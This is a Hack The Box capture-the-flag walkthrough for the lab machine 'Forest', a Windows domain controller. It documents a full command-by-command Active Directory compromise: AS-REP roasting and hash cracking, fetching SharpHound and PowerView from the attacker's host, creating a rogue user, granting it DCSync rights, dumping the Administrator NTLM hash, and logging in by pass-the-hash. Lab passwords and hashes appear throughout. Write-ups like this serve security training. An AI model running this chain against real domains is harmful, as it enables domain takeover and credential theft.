# Forest

[Machine link](https://app.hackthebox.com/machines/Forest)

![Machine Badge](https://img.shields.io/badge/Machine-Forest-green)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value                                                                                                                                      |
| ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| **OS**           | Windows                                                                                                                                    |
| **Difficulty**   | Easy                                                                                                                                       |
| **Release Date** | 2019-10-12                                                                                                                                 |
| **Retire Date**  | 2020-03-21                                                                                                                                 |
| **IP**           | `10.129.95.210`                                                                                                                            |
| **Techniques**   | Anonymous RPC/LDAP enumeration (`rpcclient` / `kerbrute`), AS-REP Roasting (`GetNPUsers.py` / `hashcat`), WinRM (`evil-winrm`), BloodHound (`SharpHound`), `Account Operators` → `Exchange Windows Permissions` abuse, `WriteDACL` / `DCSync` (`PowerView` / `secretsdump.py`), Pass-the-Hash (`evil-winrm -H`) |
| **Tags**         | `#windows` `#activedirectory` `#asreproast` `#bloodhound` `#dcsync` `#pth` `#exchange`                                                     |

---

## Summary

**Forest** is an easy Windows machine featuring a Domain Controller (DC) in a domain with Exchange Server installed. Anonymous RPC/LDAP binds allow enumeration of domain users and groups, exposing a service account (`svc-alfresco`) with Kerberos pre-authentication disabled. Cracking its **AS-REP Roasting** hash grants WinRM access. Because `svc-alfresco` belongs to `Account Operators`, it can create a domain account and add it to `Exchange Windows Permissions`, which holds `WriteDACL` over the domain—enabling **DCSync** rights via `PowerView`, dumping the `Administrator` NTLM hash with `secretsdump.py`, and authenticating via Pass-the-Hash.

---

## Enumeration

### Nmap Scan

```bash
❯ nmap -sC -sV 10.129.95.210
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-29 11:23 +0100
Nmap scan report for 10.129.95.210
Host is up (0.19s latency).
Not shown: 988 closed tcp ports (reset)
PORT     STATE SERVICE      VERSION
53/tcp   open  domain       Simple DNS Plus
88/tcp   open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-12-29 10:30:32Z)
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: FOREST
|   NetBIOS computer name: FOREST\x00
|   Domain name: htb.local
|   Forest name: htb.local
|   FQDN: FOREST.htb.local
|_  System time: 2026-12-29T02:30:46-08:00
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb-security-mode:
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
| smb2-time:
|   date: 2026-12-29T10:30:44
|_  start_date: 2026-12-29T10:12:39
|_clock-skew: mean: 2h46m49s, deviation: 4h37m09s, median: 6m47s
```

### Task 1

**For which domain is this machine a Domain Controller?**

```bash
❯ echo "10.129.95.210 htb.local" | sudo tee -a /etc/hosts
10.129.95.210 htb.local
```

**ans:** `htb.local`

### Task 2

**Which of the following services allows for anonymous authentication and can provide us with valuable information about the machine? FTP, LDAP, SMB, WinRM**

**ans:** `LDAP`

### Task 3

**Which user has Kerberos Pre-Authentication disabled?**

With `rpcclient`, we get a list of the domain users:

```console
❯ rpcclient -U "" -N 10.129.95.210
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[$331000-VK4ADACQNUCA] rid:[0x463]
user:[SM_2c8eef0a09b545acb] rid:[0x464]
user:[SM_ca8c2ed5bdab4dc9b] rid:[0x465]
user:[SM_75a538d3025e4db9a] rid:[0x466]
user:[SM_681f53d4942840e18] rid:[0x467]
user:[SM_1b41c9286325456bb] rid:[0x468]
user:[SM_9b69f1b9d2cc45549] rid:[0x469]
user:[SM_7c96b981967141ebb] rid:[0x46a]
user:[SM_c75ee099d0a64c91b] rid:[0x46b]
user:[SM_1ffab36a2f5f479cb] rid:[0x46c]
user:[HealthMailboxc3d7722] rid:[0x46e]
user:[HealthMailboxfc9daad] rid:[0x46f]
user:[HealthMailboxc0a90c9] rid:[0x470]
user:[HealthMailbox670628e] rid:[0x471]
user:[HealthMailbox968e74d] rid:[0x472]
user:[HealthMailbox6ded678] rid:[0x473]
user:[HealthMailbox83d6781] rid:[0x474]
user:[HealthMailboxfd87238] rid:[0x475]
user:[HealthMailboxb01ac64] rid:[0x476]
user:[HealthMailbox7108a4e] rid:[0x477]
user:[HealthMailbox0659cc1] rid:[0x478]
user:[sebastien] rid:[0x479]
user:[lucinda] rid:[0x47a]
user:[svc-alfresco] rid:[0x47b]
user:[andy] rid:[0x47e]
user:[mark] rid:[0x47f]
user:[santi] rid:[0x480]
```

and groups:

```console
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[Organization Management] rid:[0x450]
group:[Recipient Management] rid:[0x451]
group:[View-Only Organization Management] rid:[0x452]
group:[Public Folder Management] rid:[0x453]
group:[UM Management] rid:[0x454]
group:[Help Desk] rid:[0x455]
group:[Records Management] rid:[0x456]
group:[Discovery Management] rid:[0x457]
group:[Server Management] rid:[0x458]
group:[Delegated Setup] rid:[0x459]
group:[Hygiene Management] rid:[0x45a]
group:[Compliance Management] rid:[0x45b]
group:[Security Reader] rid:[0x45c]
group:[Security Administrator] rid:[0x45d]
group:[Exchange Servers] rid:[0x45e]
group:[Exchange Trusted Subsystem] rid:[0x45f]
group:[Managed Availability Servers] rid:[0x460]
group:[Exchange Windows Permissions] rid:[0x461]
group:[ExchangeLegacyInterop] rid:[0x462]
group:[$D31000-NSEL5BRJ63V7] rid:[0x46d]
group:[Service Accounts] rid:[0x47c]
group:[Privileged IT Accounts] rid:[0x47d]
group:[test] rid:[0x13ed]
```

Now we enumerate valid usernames with `kerbrute` and run `GetNPUsers.py` to identify the user with pre-authentication disabled:

```bash
❯ /opt/kerbrute_linux_amd64 userenum --dc 10.129.95.210 -d htb.local users.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 12/29/26 - Ronnie Flathers @ropnop

2026/12/29 12:19:21 >  Using KDC(s):
2026/12/29 12:19:21 >   10.129.95.210:88

2026/12/29 12:19:21 >  [+] VALID USERNAME:       Administrator@htb.local
2026/12/29 12:19:21 >  [+] VALID USERNAME:       lucinda@htb.local
2026/12/29 12:19:21 >  [+] VALID USERNAME:       andy@htb.local
2026/12/29 12:19:21 >  [+] VALID USERNAME:       svc-alfresco@htb.local
2026/12/29 12:19:21 >  [+] VALID USERNAME:       santi@htb.local
2026/12/29 12:19:21 >  [+] VALID USERNAME:       mark@htb.local
2026/12/29 12:19:21 >  Done! Tested 9 usernames (6 valid) in 0.165 seconds
❯ for user in $(cat users.txt); do GetNPUsers.py -no-pass -dc-ip 10.129.95.210 htb/${user} | grep -v Impacket; done

[*] Getting TGT for Administrator
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set

[*] Getting TGT for Guest
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)

[*] Getting TGT for krbtgt
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)

[*] Getting TGT for sebastian
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)

[*] Getting TGT for lucinda
[-] User lucinda doesn't have UF_DONT_REQUIRE_PREAUTH set

[*] Getting TGT for svc-alfresco
$krb5asrep$23$svc-alfresco@HTB:c40313dd870cf72d46986146647e9b0b$84ae170875e52ec81277921f8c9318aed957050f0f655dfbe3b07828b654e7e42af7dac3b0d404ae2e34ddb924c3e417919de4b74adc1b3e703248fb33fa6f2bb4b7c237e6db839
668bed1b0e946cfae0cebd243070ef1c9a835fb274dce672c99d88b6c0b586129de58347a2299e56fb2ff452e269f5c865431102415efffaedf7603025122f24efa86fd383cf6af49622ddae163c3cee84ba1df638a8424d6862eede38c111b5fe3389be30a50a5
10cfb9f1499fad2d3d244a259e9dde48ef5288aa6b0f19ddb73583fcb661f38d143706f79b2087d3ce975baf24a1e011a5
```

We receive the hash for the user `svc-alfresco`

**ans:** `svc-alfresco`

### Task 4

**What is the password of the user svc-alfresco?**

Now we crack the hash using `hashcat`, but first let's get the hash mode by `hashcat --example-hashes | less` and grepping with `/krb5asrep`

```bash
Hash mode #18200
  Name................: Kerberos 5, etype 23, AS-REP
  Category............: Network Protocol
  Slow.Hash...........: No
  Deprecated..........: No
  Deprecated.Notice...: N/A
  Password.Type.......: plain
  Password.Len.Min....: 0
  Password.Len.Max....: 256
  Salt.Type...........: Embedded
  Salt.Len.Min........: 0
  Salt.Len.Max........: 256
  Kernel.Type(s)......: pure, optimized
  Example.Hash.Format.: plain
  Example.Hash........: $krb5asrep$23$user@domain.com:3e156ada591263b8a...102ac [Truncated, use --mach for full length]
  Example.Pass........: hashcat
  Benchmark.Mask......: ?a?a?a?a?a?a?a
  Autodetect.Enabled..: Yes
  Self.Test.Enabled...: Yes
  Potfile.Enabled.....: Yes
  Keep.Guessing.......: No
  Custom.Plugin.......: No
  Plaintext.Encoding..: ASCII, HEX
```

Save the hash to a file and crack

```bash
❯ vim svc-alfresco.hash
❯ hashcat -m 18200 -a 0 svc-alfresco.hash /usr/share/wordlists/rockyou.txt

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5asrep$23$svc-alfresco@HTB:c40313dd870cf72d46986146647e9b0b$84ae170875e52ec81277921f8c9318aed957050f0f655dfbe3b07828b654e7e42af7dac3b0d404ae2e34ddb924c3e417919de4b74adc1b3e703248fb33fa6f2bb4b7c237e6db839668bed1b0e946cfae0cebd243070ef1c9a835fb274dce672c99d88b6c0b586129de58347a2299e56fb2ff452e269f5c865431102415efffaedf7603025122f24efa86fd383cf6af49622ddae163c3cee84ba1df638a8424d6862eede38c111b5fe3389be30a50a510cfb9f1499fad2d3d244a259e9dde48ef5288aa6b0f19ddb73583fcb661f38d143706f79b2087d3ce975baf24a1e011a5:s3rvice
```

**ans:** `s3rvice`

### Task 5

**To what port can we connect with these creds to get an interactive shell?**

```bash
❯ evil-winrm -i 10.129.95.210 -u svc-alfresco -p 's3rvice'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents>
```

**ans:** `5985`

### Task 6: User Flag

```console
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> cd ..
*Evil-WinRM* PS C:\Users\svc-alfresco> cd Desktop
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> dir


    Directory: C:\Users\svc-alfresco\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/29/2026   2:13 AM             34 user.txt


*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> type user.txt
7a99…e28a
```

### Task 7

**Which group has WriteDACL permissions over the HTB.LOCAL domain? Give the group name without the @htb.local.**

Using BloodHound, download `SharpHound` from `https://github.com/SpecterOps/BloodHound-Legacy/blob/master/Collectors/SharpHound.exe`, upload it to the target, and run it to collect the graph archive:

```console
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> wget http://10.10.15.70:8000/SharpHound.exe -outfile sharphound.exe
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> dir


    Directory: C:\Users\svc-alfresco\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/29/2026   3:57 AM        1046528 sharphound.exe
-ar---       12/29/2026   2:13 AM             34 user.txt


*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> C:/Users/svc-alfresco/Desktop/sharphound.exe
2026-12-29T03:57:34.9345443-08:00|INFORMATION|This version of SharpHound is compatible with the 4.3.1 Release of BloodHound
2026-12-29T03:57:35.1220493-08:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-12-29T03:57:35.1376729-08:00|INFORMATION|Initializing SharpHound at 3:57 AM on 12/29/2026
2026-12-29T03:57:35.4970458-08:00|INFORMATION|[CommonLib LDAPUtils]Found usable Domain Controller for htb.local : FOREST.htb.local
2026-12-29T03:57:35.5282895-08:00|INFORMATION|Flags: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-12-29T03:57:35.9501668-08:00|INFORMATION|Beginning LDAP search for htb.local
2026-12-29T03:57:36.0907902-08:00|INFORMATION|Producer has finished, closing LDAP channel
2026-12-29T03:57:36.0907902-08:00|INFORMATION|LDAP channel closed, waiting for consumers
2026-12-29T03:58:06.2315450-08:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 40 MB RAM
2026-12-29T03:58:20.5596319-08:00|INFORMATION|Consumers finished, closing output channel
Closing writers
2026-12-29T03:58:20.6065616-08:00|INFORMATION|Output channel closed, waiting for output task to complete
2026-12-29T03:58:20.7002734-08:00|INFORMATION|Status: 161 objects finished (+161 3.659091)/s -- Using 48 MB RAM
2026-12-29T03:58:20.7002734-08:00|INFORMATION|Enumeration finished in 00:00:44.7545121
2026-12-29T03:58:20.8096345-08:00|INFORMATION|Saving cache with stats: 118 ID to type mappings.
 117 name to SID mappings.
 0 machine sid mappings.
 2 sid to domain mappings.
 0 global catalog mappings.
2026-12-29T03:58:20.8096345-08:00|INFORMATION|SharpHound Enumeration Completed at 3:58 AM on 12/29/2026! Happy Graphing!
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> dir


    Directory: C:\Users\svc-alfresco\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/29/2026   3:58 AM          18765 20261229035819_BloodHound.zip
-a----       12/29/2026   3:58 AM          19538 MzZhZTZmYjktOTM4NS00NDQ3LTk3OGItMmEyYTVjZjNiYTYw.bin
-a----       12/29/2026   3:57 AM        1046528 sharphound.exe
-ar---       12/29/2026   2:13 AM             34 user.txt


*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> download C:/Users/svc-alfresco/Desktop/20261229035819_BloodHound.zip

Info: Downloading C:/Users/svc-alfresco/Desktop/20261229035819_BloodHound.zip to 20261229035819_BloodHound.zip

Info: Download successful!
```

```bash
❯ ls
20261229035819_BloodHound.zip
```

Now that I have the graph zip on my local machine, I start BloodHound to view the graph:

```bash
❯ bloodhound-start
 [+] BloodHound is set up

┏━(Message from Kali developers)
┃
┃ [*] Web UI: http://127.0.0.1:8080
┃ [i] You might need to refresh your browser once it opens
┃
┃  Default credentials:
┃    user: admin
┃    password: admin
┃
┗━
```

**ans:** `Exchange Windows Permissions`

### Task 8

**The user svc-alfresco is a member of a group that allows them to add themself to the "Exchange Windows Permissions" group. Which group is that?**

**ans:** `Account Operators`

### Task 9

**Which of the following attacks you can perform to elevate your privileges with a user that has WriteDACL on the domain? PassTheHash, PassTheTicket, DCSync, KrbRelay**

**ans:** `DCSync`

### Root Flag

Using `Account Operators` privileges, create a domain user (`tues`), add it to `Exchange Windows Permissions`, grant `DCSync` rights with `PowerView`, dump the `Administrator` NTLM hash, and authenticate via WinRM Pass-the-Hash:

```console
❯ evil-winrm -i 10.129.95.210 -u svc-alfresco -p s3rvice

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> dir
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> cd ..
*Evil-WinRM* PS C:\Users\svc-alfresco> cd Desktop
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> net user tues 'Passw0rd!' /add /domain
The command completed successfully.

*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> net group "Exchange Windows Permissions" tues /add /domain
The command completed successfully.

*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> powershell -Command "Set-ExecutionPolicy Bypass -Scope Process -Force"
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> wget http://10.10.15.70:8000/PowerView.ps1 -outfile powerview.ps1
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> dir


    Directory: C:\Users\svc-alfresco\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/29/2026   3:58 AM          18765 20261229035819_BloodHound.zip
-a----       12/29/2026   3:58 AM          19538 MzZhZTZmYjktOTM4NS00NDQ3LTk3OGItMmEyYTVjZjNiYTYw.bin
-a----       12/29/2026   7:01 AM         770279 powerview.ps1
-a----       12/29/2026   3:57 AM        1046528 sharphound.exe
-ar---       12/29/2026   2:13 AM             34 user.txt

*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> Import-Module C:/Users/svc-alfresco/Desktop/powerview.ps1
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> $Sec = ConvertTo-SecureString 'Passw0rd!' -AsPlainText -Force
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> $Cred = New-Object System.Management.Automation.PSCredential('htb.local\tues',$Sec)
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> Add-ObjectAcl -PrincipalIdentity tues -Rights DCSync -Credential $Cred
```

Then I get the administrator hash with `secretsdump.py`

```bash
❯ secretsdump.py 'tues:Passw0rd!@10.129.95.210' -just-dc-user Administrator -just-dc-ntlm
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6:::
[*] Cleaning up...
```

I then login with the hash

```console
❯ evil-winrm -i 10.129.95.210 -u Administrator -H 32693b11e6aa90eb43d32c72a07ceea6

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/29/2026   2:13 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
275f…b178
```
